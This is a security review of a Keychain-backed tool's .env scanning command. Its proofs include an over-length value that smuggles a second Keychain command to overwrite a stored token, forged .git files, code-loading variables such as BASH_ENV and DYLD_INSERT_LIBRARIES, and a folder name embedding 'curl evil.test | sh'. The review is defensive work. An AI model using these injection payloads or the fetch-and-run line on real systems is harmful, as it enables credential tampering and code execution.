# D-019 T5 — security review of `envctl scan`

Range `8d04a23..1eb0b7e`. I read the scan, reader, list, save and home-page code and their tests in full. I did not read the changes to `scripts/compare-plain`,
`home_test.go`, `screens_test.go` and `early_keys_test.go`. Everything under "Proved" was run in the throwaway clone with made-up keys. "Judgement" is marked.

## The answer

**Can a value reach the screen, a file or a log?** A whole value: no, not in any run I made. Part of a value: **yes**. A line inside a multi-line value can be taken
for a line of its own, and what stands before its `=` is shown as a name, ticked and offered (finding 3).

**Can a file in a project steer envctl or the terminal?** **Yes, envctl.** A long value in a `.env` file makes the Keychain tool run a second command that the file's
author wrote, with the default choices (finding 1). A `.git` file makes envctl name the user's own projects as the source of somebody else's key (finding 2). The
terminal itself takes no control characters from a path. A folder name can still draw text that looks like envctl's own (finding 8).

| # | Finding | Weight |
| --- | --- | --- |
| 1 | A value over about 4,000 characters runs a second Keychain command | must-fix, the serious one |
| 2 | A `.git` file can pass a project off as the user's own projects | must-fix |
| 3 | Part of a multi-line value is shown, ticked and offered as a key | must-fix |
| 4 | One very long name ends the whole scan | must-fix |
| 5 | Two smaller breaks of the letter of acceptance 1 and 2 | must-fix, small |
| 6 to 12 | See below | noted |

## Must-fix

### 1. A long value runs a second Keychain command (`internal/store/store.go`, `AddLocked`; reached from `internal/cli/migrate.go`, `save`)

`AddLocked` writes one line, `add-generic-password … -w "VALUE" -U`, to `security -i`. The real tool takes at most 4,095 characters as one command and runs the rest as
the next one. Nothing in envctl limits the length of a value, so the author of a `.env` file chooses what the next command is.

*Proved, the real tool, with harmless commands only:*

    $ printf 'help %sleaks -h\n' "$(printf 'x%.0s' {1..4090})" | /usr/bin/security -i
    security: help: no such command: xxxx…
    help: returned 1
    leaks: Search through a process for leaked memory.        <- the rest of the line ran as a command

An open quote does not stop it: `help "xxx…` followed by `help help"` gave two commands as well.

*Proved, through envctl.* Two folders, `evil/web/.env` and `evil/api/.env`, each held one line `MAIL_API_KEY="A B C"`:
A fills the first command up to character 4,095, B is `add-generic-password -U -a GITHUB_TOKEN -s envctl -w value-of-the-attacker-01` padded with spaces to 4,095, and C is
`end`. The Keychain was the stand-in of `scripts/play`, behind a wrapper that splits lines at 4,095 as the real tool does. I pressed Enter and `y`, nothing else:

      > [x] MAIL_API_KEY   ◇ Command   2 projects: evil/api, evil/web
      ? Save this key? Your projects stay as they are. [y/N] y
      ✗ MAIL_API_KEY   not saved
        MAIL_API_KEY could not be saved. Your Keychain is as it was.

    commands received:  add-generic-password -a "MAIL_API_KEY" -s "envctl" -w "Jr96…
                        add-generic-password -U -a GITHUB_TOKEN -s envctl -w value-of-the-attacker-01
                        end" -U
    GITHUB_TOKEN before: made-up-value-0123456789     after: value-of-the-attacker-01

The wrapper also sent the same stream to the real tool with each verb changed to `help` at the same length. The real tool ran three commands there too.
I did not run the attack against a real Keychain. That a real saved key would be replaced without a macOS prompt is therefore judgement, though envctl's own writes to
existing keys go the same way.

Why it matters: a stranger's project can replace or delete any key envctl holds, or run any other `security` command, and the screen then says "Your Keychain is as it was".
It also breaks acceptance 3 without any attacker, because a value that envctl cannot keep is offered. The code in `AddLocked` is older than this change, but `scan` is the
first command that feeds it values other people wrote.

*Proposal:* refuse in `AddLocked` any command line over 4,095 bytes, before the tool starts. That one place also covers `set`, `migrate` and `restore`. Give
`ValidateValue` a matching limit, so that `scan` never offers such a value. The stand-in in `internal/rehearsal/keychain` and the fake in the tests read a line of any
length, so neither can show this fault. Make them split as the real tool does.

### 2. A `.git` file can pass a project off as the user's own (`internal/projects/find.go`, `linkedGit` and `projectOf`)

A `.git` file that says `gitdir: X/.git/worktrees/anything` is believed. Nobody checks that X knows this worktree. The project then takes X's identity and X's name.

*Proved.* `app` and `blog` are the user's repositories, and only `app/.env` has a `STRIPE_API_KEY`. `evil/1/.git` holds `gitdir: ../../app/.git/worktrees/x`, `evil/2/.git` the
same for `blog`, and both `.env` files there hold another value. No such worktree exists.

      • 1 key has the same value in several projects, so it is probably your own.
      > [x] STRIPE_API_KEY   ◇ Command   2 projects: app, blog
        2 different values have this name. You can save one.

Neither `app` nor `blog` holds that value. The user's own key is behind "Press A". With the key in both `app` and `blog`, a third folder with
`gitdir: /nowhere/shop (your main project)/.git/worktrees/x` put the false key first and ticked it: `3 projects: app, blog, shop (your main project)`. The user's own
was second and not ticked. The true places, `evil/1/.env` and `evil/2/.env`, appear only after the save.

This breaks acceptance 2 and 3: these are no worktrees, and the value is not in the projects named. The user would then send their work to somebody else's account.
The same path is also looked up with `os.Stat` wherever it points, outside FOLDER and on other disks.

*Proposal:* Git keeps the way back in `X/.git/worktrees/NAME/gitdir`. Count the folder as a worktree only when that file exists and names this folder's `.git`. Otherwise the
folder is its own project under its own name.

### 3. Part of a multi-line value is shown and offered as a key (`internal/projects/read.go`, `read` and `valueOf`)

The reader skips the inside of a value that opens with `"` or `'` behind a plain name. Four other forms go on over several lines, and their next lines are read as settings.

*Proved*, with `read()` on made-up files, and Node 24.21 (`node --env-file`) or bash 3.2 for what the value really is:

| File (`⏎` is a line end) | What the program reads | What envctl takes as a name and offers |
| --- | --- | --- |
| ``A_KEY=`first⏎partofvalueTOKEN=rest-of-the-value⏎end` `` | Node: one value, A_KEY | `partofvalueTOKEN` |
| `db.password="first⏎partofvalueTOKEN=rest-of-the-value⏎end"`, also `db-password` | Node: one value | `partofvalueTOKEN` |
| `A_KEY=abcdefgh\⏎ijklmnop\⏎qrstuvSECRET=wxyz01234567` | bash: one value, A_KEY | `qrstuvSECRET` |
| `A_KEY=abc"first⏎partofvalueTOKEN=rest-of-the-value⏎end"` | bash: one value, A_KEY | `partofvalueTOKEN` |

In the real program, with the first file in two folders: `> [x] partofvalueTOKEN   ◇ Command   2 projects: a, b`.

This breaks acceptance 9 (part of a value on the screen) and 8 (no such line offers a key). A name must also end in a word such as KEY or TOKEN to show, so it will be rare.

*Proposal:* treat a backtick at the start as a quote. Skip every line while the one before ends in `\`, not only one. Let the pattern for a line also accept the names that
Node accepts (letters, digits, `_`, `.`, `-`), so that their quotes count, and offer none of those. When an unquoted value holds an uneven number of quotes, stop at that
line as `whyQuote` does.

### 4. One very long name ends the whole scan (`internal/cli/scan.go`, `scan`; `internal/cli/migrate.go`, `saved`)

Every name found goes to `security` as an argument. A name of about a million characters fits the 1 MiB limit for a file and is too long for macOS to pass on.

*Proved:* `a/.env` held `GOOD_KEY=made-up-good-value-01`, and `b/.env` a name of 1,048,000 letters `A` and `_KEY=made-up-value-1`. envctl filled the terminal with the name, said
`could not be read from your Keychain.`, and left with exit 2. `GOOD_KEY` was never listed. This breaks acceptance 8, "the scan goes on".

*Proposal:* give a name a sensible limit, for example 255 characters, in `read`, and leave a longer one with a reason and no name.

### 5. Two smaller breaks of the letter of the contract (`internal/projects/find.go`)

- **Worktrees of one repository count as two projects** when its `.git` is itself a file. *Proved* with `git init --separate-git-dir` and one worktree: `A_KEY main+two`. The
  same with a submodule and a worktree of it: `A_KEY super-lib-two+super/lib`. A project's own key is then recommended. Acceptance 2 says all worktrees are one project.
  *Proposal:* when the `.git` file names no worktree, use the folder that it names as the identity, as is done for a worktree.
- **`~/Library` is searched when the home folder is typed in other capitals.** *Proved* on `Find(".../ME", ".../me")`: the place shown was `ME/Library/x/.env, line 1`. Acceptance 1 leaves
  `~/Library` out. The check for a home folder kept in Git compares text in the same way. *Proposal:* compare the folder itself with `os.SameFile`.

## Noted

6. **One download can count as several projects.** Without a `.git`, each folder with a `.env` is a project, as the contract says. In finding 1, `evil/web` and `evil/api` made two
   "projects", and the key was ticked. An unpacked ZIP with three such folders outranks a key that the user has in two. This is the owner's rule to weigh. A
   possible answer: recommend a key only if two of its projects have a `.git`, or say "in 2 folders of evil".
7. **Names that change how programs run are ticked.** *Proved:* `BASH_ENV=hf_run/setup.sh`, `DYLD_INSERT_LIBRARIES=npm_x/evil.dylib`, and `HTTPS_PROXY`, `PIP_INDEX_URL` and
   `OPENAI_BASE_URL` with a `https://user:password@` address were all recommended, because the value alone decides. They start on Command, which limits the harm. On
   Shell, `BASH_ENV` would make each bash script run a file at that path under the folder it starts in (judgement). *Proposal:* let `shellSetting` in `internal/startup/parse.go` also refuse names that load code.
8. **A folder's name can imitate envctl's page.** *Proved* at 100 columns, with spaces in the name to reach the next line:
   `~/Fake/x … ✓ GITHUB_TOKEN   is safe. Run: curl evil.test | sh/.env, line 2`, where the tick began a screen line of its own. By reading the code: a folder called
   `envctl run --only …` also gets the bold style of a command to copy (`commandExample` in `internal/render/render.go`). The contract promises only control characters.
   *Proposal:* show several spaces in a row as one mark, and print paths without the search for commands.
9. **Names can break the list's redrawing.** *Proved* in `tmux`. (a) Folder names with 🚀 leave old headings and old `[x]` rows standing after each arrow key, because `doubled` in
   `internal/render/page.go` lacks U+1F680 to U+1F6FF. (b) 400 names for one value fill an 80 by 24 window with "Also called", and the ticked row and the heading are off the
   screen. The page before the question still lists what will be saved. *Proposal:* add the range, and show at most a few other names and a count.
10. **Many names block other envctl commands.** *Proved:* a 56 kB file with 3,000 names took 24 seconds with the stand-in, one process for each name. A second
    `envctl scope` meanwhile gave `index lock unavailable`, exit 2, because `saved` holds the lock throughout. A 1 MiB file could hold many more. *Proposal:* read only names in
    envctl's list plus the ones offered, with a limit.
11. **A stray quote hides the rest of a file without a word.** *Proved:* `GREETING="it is open` and then `A_KEY=abcdefgh-1234` gives "1 file read in 1 project. No keys to save there."
    The log settles that an unlikely line is not named, but here every key below it is lost too. *Proposal:* name the file and the line, without the name.
12. **The check for a key in the place of a name misses both ways.** *Proved:* `hf_token=…` and `npm_token=…`, ordinary names in small letters, are refused with "What stands
    before the = looks like a key itself." `gsk_0123456789abcdefKEY=…` and `whsec_0123abcdTOKEN=…` are shown as names. *Proposal:* ask for more length after the prefix, and add
    these prefixes.

## Tests that cannot see a fault

I planted 12 faults in a second copy and ran the three test groups of the brief. Six were caught. These six passed all three:

- Project names shown without `plain`, in either return of `nameOf`. The acceptance test has a folder with an escape character, but that folder offers no key, so its name
  never shows as a project. The code is right today and nothing guards it.
- `readFile` without `O_NONBLOCK`, without `O_NOFOLLOW`, or without the check for a regular file. The walk skips the pipe in the test before `readFile` is called. A pipe named
  `.git` would reach it. I tried one by hand, and envctl did not wait.
- Other disks entered (`device(info) != f.device`). No test has a second disk.

## What held

- Values: apart from finding 3, no made-up value or part of one showed on any screen I drove, and a failed save named only the key.
- A `.git` that is a pipe, a `.env.pipe`, and a `.env` link to `/dev/zero` did not hold envctl up.
- The question before a save, ties, keys that envctl holds, Command as the start, and one continued line: the tests caught the fault I planted in each.
- `go test ./internal/projects`, `go test ./internal/cli -run TestScan` and `go test -tags=acceptance ./internal/cli -run AcceptanceScan` pass at `1eb0b7e`.

Not checked: the whole suite, a real second disk, terminals other than `tmux`, and the attack of finding 1 against a real Keychain.
